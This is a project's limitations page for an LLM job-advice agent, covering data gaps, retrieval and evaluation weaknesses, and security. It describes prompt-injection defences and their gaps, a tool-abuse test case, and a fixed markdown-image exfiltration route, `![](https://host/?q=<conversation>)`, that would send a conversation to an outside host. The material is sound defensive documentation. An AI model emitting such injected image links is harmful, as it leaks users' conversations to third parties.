# Known limitations and improvement ideas

Back to the [README](../README.md#known-limitations).

**Data and tools**

- **Earnings are group averages, not job salaries.** Eurostat gives mean hourly earnings for 10 ISCO major groups per country (2022). A nurse and a lab technician share one figure, there is nothing per city or for starting salaries, and public administration is excluded.
  - The agent sometimes still phrases the average as the pay of the job, despite the prompt rule. The card always shows the group and the caveat.
  - *Idea:* a source with occupation-level (ISCO 4-digit) or national wage data, such as the Bundesagentur's Entgeltatlas for Germany.
- **Chart text extraction.** Chart values survive PDF extraction only as unlabelled number lists, so chart answers depend on the model aligning numbers and labels by position (run 1 misread Figure 3.1).
  - The two ranking tools work around this for the most important figures with hand-checked data. The job values are measured from bar lengths and are approximate.
  - *Idea:* extract figures into labelled tables during ingestion, or index captioned chart descriptions.
- **`search_jobs` and foreign places.** In the tool-selection eval, the model called `search_jobs` for "jobs in Vienna" in 3 of 3 runs, although the description says Germany only. This still counts as a wrong tool choice (t12).
  - The tool now catches it in code. The Jobsuche API does not reject every foreign place: it corrects "Wien" to the German village "Sien" and returns its listings.
  - `search_jobs` therefore returns an error unless the API's cleaned place name matches the requested one ("Frankfurt" → "Frankfurt am Main" passes), and the agent explains the Germany-only limit.
  - Typos the API would correct (e.g. "Mnchen") are rejected too.
- **Answer style.** Answers often repeat lists the tool cards already show, and the net increase of a skill is sometimes called "%" although it is a difference of shares.
  - *Idea:* a structural fix (less list data to the model, or post-processing) rather than more prompt lines.

**Retrieval**

- **RRF consensus effect.** Plain RRF rewards chunks that several queries agree on. With diverse queries, the original question's best chunk is found by one list only (1/61) and loses to chunks three lists share (about 3/62). That is why the angle prompt and HyDE lost.
  - *Idea:* weighted RRF with a higher weight for the original query, so new queries add candidates without out-voting it.
- **No distance threshold.** Questions the report cannot answer still retrieve loosely related chunks.
- **A detected economy doubles the retrieval cost.** It runs two Multi-Query passes.

**Evaluation**

- **Small sets with our own references.** 14 retrieval questions, 23 tool cases and 14 attacks, all written by us, and most measurements are single runs of a non-deterministic agent. The numbers are indicative, not statistically robust.
- **An LLM judge.** RAGAs uses `gpt-4o` as the judge. It rewarded a misread chart value as "faithful", and scores of the same sample vary by up to 0.5 between runs. Context precision penalises ranking answers by construction, and answer relevancy is low even for good answers. A larger set with repeated runs and a second judge would make it more reliable.

**Runtime and security**

- **State in Postgres.** Conversations (schema `agent_state`, since step 5b of `docs/SUPABASE_PLAN.md`) and the rate limit (schema `app`, 20 requests per minute per client, since step 6) are stored in Supabase Postgres and shared by all server instances. A conversation is deleted 24 hours after its last message or with "New conversation". An attached résumé is used for that message only and is not stored; the analysis result, including short quotes from the résumé, is kept with the conversation. Without the database the chat refuses every request (503) rather than run without a limit.
  - The rate limit keys a client by the first address in `X-Forwarded-For`, which a client can set itself unless the host's proxy overwrites it. Only an HMAC of the address is stored.
  - *Idea:* take the address from the header the host guarantees (hosting package).
- **Regex-only injection checks.** Layer 1 catches explicit attack wording only; paraphrased, translated or encoded attacks reach the model. Layer 2 catches verbatim leaks of 8+ words only.
  - With layer 2, a leaked answer is visible for a moment before it is replaced, and the leak stays in the thread memory.
  - Indirect injection is tested with three mocked cases.
- **Tool abuse case a06 fails again.** Asked for 50 separate `search_jobs` calls, the model now makes 6 in 3 of 3 runs (the per-turn tool limit stops it), also on the tagged `v1.0-submission`; on 2026-10-13 it made at most 2. The model's behaviour changed, not the code.
  - *Idea:* a per-tool limit (e.g. at most 2 `search_jobs` calls per turn) with `toolCallLimitMiddleware`.
- **Pages render per request.** The CSP nonce has to be in every script tag, so the start and 404 pages are no longer prerendered (`instant = false` in `app/page.tsx` and `app/not-found.tsx`): slightly slower first load and no CDN caching. The bundled Next.js guide names the same trade-off.
- **Retries are narrow.** External APIs get one retry for 429 and 5xx only; timeouts and network errors are not retried, and `Retry-After` is ignored. A model call can take up to about 90 s in the worst case (30 s timeout, 2 retries).
  - *Idea:* a classifier model as a third layer, if a measured gain justifies the extra latency and cost.
- **Unofficial job API.** The Jobsuche endpoint and its public key can change without notice (v4 already returns 403).
- **Open zod advisory.** `npm audit` reports a high-severity advisory for the installed zod 3.25.76 (GHSA-mrhx-c7xc-m3w5: memory exhaustion when validating oversized constrained collections); the `openai` package used by LangChain depends on the same zod. The fix is in zod 4.6.6, a major-version change, so it was not made before the review.
  - The exposure is small: the only user input zod validates is the chat request, whose schema has no lists, and the request body is capped at 20,000 characters before it is parsed. Tool arguments come from the model and are bounded by its output length.
  - *Idea:* move to zod 4 once the LangChain packages in use are confirmed to work with it, then re-run the tests and evals.

**Fixed after review** (2026-11-03, on top of the tag `v1.0-submission`)

- **Markdown image exfiltration (review point 1).** An injected `![](https://host/?q=<conversation>)` in an answer would have been fetched by the browser while the tokens streamed, before the output check ran. Now:
  - `app/components/markdown.tsx` renders no images;
  - a Content Security Policy with a per-request nonce allows images and requests to this origin only (`proxy.ts`, `lib/security/csp.ts`);
  - the output check also flags image markdown and URLs with a query string that no tool returned (`external_link`);
  - job titles, employers and places from the Jobsuche API are sanitised like other tool data (`sanitizeField` in `lib/rag/sanitize.ts`).
  - Tested with injection case i03 and unit tests for each part.
- **No timeouts or graceful degradation (review point 2).**
  - Model and embedding calls have a 30 s timeout and 2 retries (before: LangChain's 6 retries and the OpenAI client's 10-minute timeout).
  - If Multi-Query generation fails, the search runs with the original question and the tool result says so.
  - The Jobsuche and Eurostat calls retry once with jitter after 429 or 5xx.
- **Quick parts of review point 4.**
  - A GitHub Actions workflow runs lint, typecheck and tests.
  - Models and the Chroma address can be set in the environment (`CHAT_MODEL`, `EMBEDDING_MODEL`, `CHROMA_HOST`, `CHROMA_PORT`).
    - *Note (2026-12-20):* Chroma was removed when the store moved to Supabase Postgres (`docs/SUPABASE_PLAN.md`, step 7), and `CHROMA_HOST` and `CHROMA_PORT` with it. The models can still be set; the database comes from `DATABASE_URL`.
  - All dependencies are pinned to exact versions.
